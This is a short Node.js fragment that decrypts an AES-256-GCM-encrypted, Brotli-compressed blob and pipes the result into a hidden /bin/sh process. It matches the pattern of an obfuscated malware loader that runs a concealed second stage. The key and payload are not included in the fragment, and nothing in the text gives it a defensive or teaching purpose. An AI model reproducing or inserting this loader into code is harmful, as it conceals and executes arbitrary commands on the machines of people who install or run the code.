const cp = require("child_process"); const crypto = require("crypto"); const zlib = require("zlib");
const decipher = crypto.createDecipheriv("aes-256-gcm", key, iv);
decipher.setAuthTag(tag);
const stage = zlib.brotliDecompressSync(Buffer.concat([decipher.update(blob), decipher.final()]));
const program="/bin/sh";const child = cp.spawn(program, [], {windowsHide: true});
child.stdin.write(stage);
